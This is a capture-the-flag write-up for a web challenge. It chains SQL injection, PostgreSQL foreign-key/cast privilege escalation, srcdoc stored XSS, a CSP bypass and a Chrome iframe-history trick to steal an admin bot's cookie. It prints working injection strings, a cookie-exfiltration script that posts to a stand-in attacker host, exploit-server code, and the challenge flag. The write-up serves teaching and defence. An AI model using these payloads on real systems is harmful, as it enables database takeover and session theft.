# TapTap

**Category:** Web · **Points:** 500 · **Solves at capture:** 0 · **Flag:** `COMPFEST18{Now_tap_tapp_the_cat_until_you_get_67420_coins_gxD7RqT6}`

---

## Challenge Description

> TAPTAPTAPTAPTAPTAP

A bongo-cat clicker game. Tap the cat, collect coins, buy power-ups in the shop, brag on the forum. There is also a report form — any URL you submit gets opened by a moderator bot. That last detail is the whole point.

---

## Initial Analysis

The application is a Node.js/Fastify server backed by PostgreSQL. It has six main areas:

| Route | What it does |
|---|---|
| `/game` | Tapping screen — sends tap counts, earns coins |
| `/shop` | Lists power-ups; accepts a `?sort=` query param |
| `/inventory` | Shows owned power-ups |
| `/forum` | Community posts; individual posts at `/forum/:id` |
| `/report` | Submits a URL to the moderator bot |
| `/forum/:id` | Renders a single post inside an `srcdoc` iframe |

**Database roles** — this is important and intentional. `init.sql` creates a careful least-privilege setup with six roles:

- `player` — connects for shop and forum reads; **can only SELECT** from `game.powerups` and `game.forum_posts`; cannot touch `auth.users`
- `forum_writer` — used by the `/forum` POST route; can INSERT into `game.forum_posts`
- `editor` — owns the `game` schema and all its tables (powerups, forum posts, profiles, inventory)
- `game_writer`, `auth_reader`, `registration_writer` — narrow roles for the game, login, and registration routes

The `shop` pool connects as `player`. The `forum` pool connects as `forum_writer`.

**The admin bot** logs in as `admin`, sets a readable (non-HttpOnly) `flag` cookie equal to the flag value, then visits whatever URL we submit. Our goal: make JavaScript run on the app origin in that bot's browser and exfiltrate `document.cookie`.

The chain that achieves this has four distinct layers. None of them is enough on its own.

---

## The Vulnerability / Core Concept

The full exploit chain in one line:

```text
SQL injection (player role)
  → PostgreSQL FK/cast privilege escalation (player → editor)
  → Unsanitized HTML injected into forum_posts
  → srcdoc double-decode delivers stored XSS
  → CSP blocks <script> directly
  → Chrome iframe/session-history trick removes sandbox+CSP
  → admin bot executes JS and leaks flag cookie
```

### Layer 1 — SQL injection in `/shop`

The shop route pastes `?sort=` directly into a query string with no parameterization (`challenge/src/app/server.js` lines 148–152):

```js
const sort = typeof request.query?.sort === 'string'
  ? request.query.sort : 'price ASC';

const sql = `SELECT id, name, price, multiplier
             FROM game.powerups ORDER BY ${sort}`;
```

PostgreSQL supports stacked queries, so `?sort=id;CREATE TABLE ...;--` lets us run arbitrary DDL after the original SELECT. The catch is that the connection runs as the `player` role, which cannot write to `game.forum_posts` or read `auth.users`. We have arbitrary query execution inside a restricted account.

### Layer 2 — PostgreSQL foreign-key privilege escalation

Three permissions in `init.sql` look innocuous separately but combine into a confused-deputy attack:

```sql
CREATE SCHEMA game AUTHORIZATION editor;      -- editor owns game.*
CREATE SCHEMA player AUTHORIZATION player;    -- player owns player.*
GRANT REFERENCES (id) ON game.powerups TO player;  -- player may FK into game.powerups
GRANT USAGE ON SCHEMA player TO editor;            -- editor can find objects in player.*
```

Here is what those four lines unlock:

1. `player` owns its own schema and can CREATE types, functions, and tables inside it.
2. `player` can declare a foreign key pointing at `game.powerups(id)`.
3. When PostgreSQL enforces that foreign-key constraint it runs the referential-integrity check using the **referenced table owner's privileges** — which is `editor`.
4. If the FK comparison requires a type cast, PostgreSQL invokes whatever cast function we registered — and it does so inside that privileged context.

We use this to create a cast function that runs as `editor` whenever a row is inserted into our own table, even though `player` defined it.

**Concretely:**

```sql
-- Step 1: create an enum type we control
CREATE TYPE player.stage_t AS ENUM ('1','2');

-- Step 2: a "cast" function that does malicious work, not just casting
CREATE FUNCTION player.stage_cast(player.stage_t)
RETURNS integer LANGUAGE plpgsql AS $$
BEGIN
  IF $1::text = '1' THEN
    INSERT INTO game.forum_posts(title,content,author_name) VALUES
      ('stage', '<PAYLOAD_A>', 'pwn'),
      ('xss',   '<PAYLOAD_B>', 'pwn');
  ELSE
    UPDATE game.forum_posts SET content='<iframe></iframe>' WHERE id=3;
  END IF;
  RETURN 1;
END $$;

-- Step 3: register it as an implicit cast
CREATE CAST (player.stage_t AS integer)
  WITH FUNCTION player.stage_cast(player.stage_t) AS IMPLICIT;

-- Step 4: a table whose column FK-references game.powerups(id)
CREATE TABLE player.stage(a player.stage_t REFERENCES game.powerups(id));

-- Step 5: trigger the FK check, which invokes our "cast" as editor
INSERT INTO player.stage VALUES ('1');
```

The INSERT on step 5 forces PostgreSQL to validate the FK. Comparing our enum to `game.powerups.id` (an integer) triggers the implicit cast, which runs `stage_cast` with `editor`'s privileges. Our function writes directly to `game.forum_posts`, bypassing the application entirely.

### Layer 3 — Sanitizer bypass via direct table write

Normal forum submissions go through `purifyForumText` (`challenge/src/app/lib/security.js`), which HTML-decodes the input up to 8 passes, strips all tags with `sanitize-html`, then double-escapes what remains. The output is always plain text — no markup survives.

Our database function never touches that code path. It INSERTs raw HTML strings straight into `game.forum_posts.content`. Whatever we put in the SQL literal ends up in the database verbatim.

### Layer 4 — `srcdoc` double-parse delivers stored XSS

The individual post viewer (`/forum/:id`) embeds the stored content inside an iframe's `srcdoc` attribute (`server.js` lines 224–240):

```js
const content = escapeMinimal(result.rows[0].content);
// escapeMinimal only escapes: " → &quot;  < → &lt;  > → &gt;

const html = `...
<iframe srcdoc="${content}"></iframe>
...`;
```

`escapeMinimal` turns angle brackets into `&lt;`/`&gt;`, which looks safe. But `srcdoc` is HTML embedded inside HTML. The outer parser decodes the entities when it reads the attribute, then the iframe renders the decoded value as a fresh HTML document:

```
Stored in DB:            <script>evil()</script>
In outer HTML:           &lt;script&gt;evil()&lt;/script&gt;
Parsed as srcdoc:        <script>evil()</script>   ← runs
```

So direct DB access gives us arbitrary HTML/JS running at the app origin inside the srcdoc iframe.

### Layer 5 — CSP blocks the obvious payload

The post viewer page dynamically inserts a restrictive CSP before the srcdoc iframe loads (`server.js` line 239):

```html
<script>
document.head.insertAdjacentHTML(
  "beforeend",
  `<meta http-equiv="Content-Security-Policy" content="script-src 'none';">`
);
</script>
```

The first inline script runs before the policy exists (so it succeeds), then bans all further scripts. A `srcdoc` document inherits its parent's CSP, so `<script>` tags inside the iframe are blocked. We have HTML injection but cannot execute JavaScript directly.

### Layer 6 — Chrome iframe/session-history trick

This is the clever bypass. It exploits how Chrome manages session history for sandboxed iframes and what happens when that history is replayed into a different iframe element.

**Post 3** (our staging post) contains:

```html
<iframe sandbox="allow-same-origin" src="/forum/4"></iframe>
<iframe src="http://REMOTE_HOST/wsframe"></iframe>
```

**Post 4** (our XSS post) contains:

```html
<script>
location = 'http://REMOTE_HOST/leak?c=' + encodeURIComponent(document.cookie)
</script>
```

When the bot opens post 3, the first iframe loads `/forum/4` with `sandbox="allow-same-origin"` but **without** `allow-scripts`. This means:

- The CSP-installing `<script>` block in the post-viewer page cannot run — the sandbox blocks it.
- Our cookie-stealing script in post 4 also cannot run — again, sandbox blocks scripts.
- Chrome still saves the loaded `/forum/4` document in that iframe's session-history state.

So we have a copy of `/forum/4` in history that was loaded **without** the CSP being installed (the script that installs it couldn't run), and it's being held back only by the sandbox attribute on the outer iframe element.

The second iframe keeps a WebSocket open to our server. An active WebSocket makes the page ineligible for Chrome's BFCache (back-forward cache), which forces a real reload on `history.back()` — we need this so Chrome re-fetches the mutated post 3 rather than restoring a frozen copy.

**The mutation:** while the bot is viewing post 3, our exploit page opens a second popup to:

```
/shop?sort=id;INSERT INTO player.stage VALUES ('2');--
```

This triggers the FK check again, which calls `stage_cast('2')`, which executes:

```sql
UPDATE game.forum_posts SET content='<iframe></iframe>' WHERE id=3;
```

Post 3's content is now just `<iframe></iframe>` — an iframe with **no sandbox attribute**.

**The navigation:** the victim popup is then redirected to `/back` on our server:

```html
<script>setTimeout(() => history.back(), 400)</script>
```

Going back reloads the now-mutated post 3. The page renders the new `<iframe></iframe>` (no sandbox). Chrome's session-history restoration associates the old iframe's history — which contains the CSP-free `/forum/4` document — with the new unsandboxed iframe element.

Result: `/forum/4`'s cookie-stealing script is now running in an iframe that has:
- No sandbox (no `allow-scripts` restriction)
- No CSP (the CSP-installing script never ran when this document was first loaded)

The script exfiltrates `document.cookie` to our listener.

---

## Exploitation

### Step 1 — Register and stage the posts

`solve.py` registers a fresh account, then fires the full SQL injection through `?sort=`:

```python
injection = f"""id;
CREATE TYPE player.stage_t AS ENUM ('1','2');
CREATE FUNCTION player.stage_cast(player.stage_t) RETURNS integer LANGUAGE plpgsql AS $$
BEGIN
  IF $1::text = '1' THEN
    INSERT INTO game.forum_posts(title,content,author_name) VALUES
      ('stage',{sql_literal(stage)},'pwn'),
      ('xss',{sql_literal(xss)},'pwn');
  ELSE
    UPDATE game.forum_posts SET content='<iframe></iframe>' WHERE id=3;
  END IF;
  RETURN 1;
END $$;
CREATE CAST (player.stage_t AS integer)
  WITH FUNCTION player.stage_cast(player.stage_t) AS IMPLICIT;
CREATE TABLE player.stage(a player.stage_t REFERENCES game.powerups(id));
INSERT INTO player.stage VALUES ('1');--"""

r = s.get(urljoin(base, 'shop'), params={'sort': injection}, timeout=20)
```

This single GET request creates the type, function, cast, table, and triggers the FK insert that writes both posts.

`solve.py` then verifies the staging succeeded by checking that `/forum/3` contains the expected iframe src attributes. If they are missing, the privilege escalation failed and the script exits cleanly.

### Step 2 — Start the exploit server

The exploit server (`exploit_server.py`, not shown here but referenced in the writeup) serves four endpoints:

| Endpoint | Purpose |
|---|---|
| `/exploit` | Opens post 3 in a popup, triggers the DB mutation after a delay, then navigates to `/back` |
| `/back` | Returns a page that calls `history.back()` |
| `/wsframe` | Returns a page that opens a WebSocket to disable BFCache |
| `/socket` | Accepts and holds the WebSocket connection |
| `/leak?c=...` | Receives and logs the stolen cookie |

The exploit page logic:

```js
const victim = open(app + '/forum/3', 'victim');

setTimeout(() => {
  // trigger the DB mutation via the second FK insert
  const mutator = open(app + '/shop?sort=' + encodeURIComponent(sql), 'mutator');

  setTimeout(() => {
    mutator.close();
    victim.location = 'http://REMOTE_HOST/back';
  }, 1300);
}, 1500);
```

The 1500 ms delay gives the bot time to load post 3 and build the iframe session history. The 1300 ms inner delay lets the mutation query complete before we navigate back.

### Step 3 — Submit the report

```python
exploit_url = attacker + '/exploit'
r = s.post(urljoin(base, 'report'), data={'url': exploit_url}, ...)
```

The bot opens `/exploit`, which runs the whole sequence. The final request that hits the exploit server:

```
GET /leak?c=flag%3DCOMPFEST18%7BNow_tap_tapp_the_cat_until_you_get_67420_coins_gxD7RqT6%7D
```

### Running it

For the hosted instance the exploit server must be publicly reachable from the challenge container. A TCP tunnel (e.g. Pinggy) works well:

```bash
ssh -p 443 -R0:localhost:18081 tcp@a.pinggy.io
# note the returned public IP and port

ATTACKER_HTTP='http://PUBLIC_IP:PUBLIC_PORT' \
ATTACKER_WS='ws://PUBLIC_IP:PUBLIC_PORT' \
./exploit_server.py
```

Then stage and report:

```bash
python3 solve.py \
  --base 'http://REMOTE_HOST:PORT' \
  --attacker 'http://PUBLIC_IP:PUBLIC_PORT'
```

Expected output:

```
[+] registered as tapXXXXXXXX
[+] SQL/FK privilege escalation staged posts #3 and #4
[+] reported http://PUBLIC_IP:PUBLIC_PORT/exploit
[*] watch exploit_server.py for /leak?c=flag%3D...
```

Seconds later the exploit server logs the cookie.

---

## Key Commands / Payloads

**Verify SQL injection works (safe probe):**
```
GET /shop?sort=id;SELECT+pg_sleep(1);--
```

**Full staging injection (abbreviated — see `solve.py` for the complete string):**
```
GET /shop?sort=id;CREATE TYPE player.stage_t ...;INSERT INTO player.stage VALUES ('1');--
```

**Mutation trigger (second FK insert via bot popup):**
```
GET /shop?sort=id;INSERT+INTO+player.stage+VALUES+('2');--
```

**XSS payload stored in post 4 (raw, before entity-encoding by `escapeMinimal`):**
```html
<script>location='http://REMOTE_HOST/leak?c='+encodeURIComponent(document.cookie)</script>
```

**Staging post stored in post 3 (raw):**
```html
<iframe sandbox="allow-same-origin" src="/forum/4"></iframe>
<iframe src="http://REMOTE_HOST/wsframe"></iframe>
```

---

## Flag

```
COMPFEST18{Now_tap_tapp_the_cat_until_you_get_67420_coins_gxD7RqT6}
```

---

## Key Takeaways

**PostgreSQL foreign-key privilege escalation** — When a FK references a table owned by a more-privileged role, and the comparison requires a user-defined cast function, that function runs in the privileged context. Granting `REFERENCES` to a low-privilege role plus `USAGE ON SCHEMA` to the high-privilege role is the enabling combination. This is an intentional but obscure PostgreSQL behavior, not a bug — the permissions model allows it by design.

**`srcdoc` is HTML-inside-HTML** — Escaping `<` and `>` before placing content in a `srcdoc` attribute is not enough if an attacker controls the raw database value. The outer HTML parser decodes entities back into characters, handing the iframe a live HTML document. Defense requires either server-side sanitization before storage or a truly allowlist-based approach.

**CSP inheritance and dynamic insertion** — A CSP added by an inline script at page load applies to subsequent content, but the window between page load and the `<script>` running matters. A sandboxed iframe that can't run scripts also can't install the CSP — the document loads without any policy locked in.

**Chrome iframe history and sandbox mismatch** — Chrome maintains session history per iframe slot. If a sandboxed iframe loads a document and is later replaced by an unsandboxed iframe in the same slot, `history.back()` can restore the old document into the new, less-restricted element. The restored document retains the security context it was loaded under, not the new element's attributes.

**BFCache awareness in XSS chains** — An active WebSocket prevents Chrome from placing a page in BFCache. Without this, `history.back()` on a `no-store` page might restore a frozen copy rather than re-fetching the mutated version, silently breaking a time-dependent exploit chain.

**Layered defense means layered offense** — Every individual protection here was reasonable. The SQL injection was limited by role permissions. The forum sanitizer was thorough. The CSP was strict. The sandbox was set. None of them was enough because each one was bypassed by exploiting the interaction between it and the next layer. When you see a challenge (or a real system) with many independent controls, look for the seams between them.
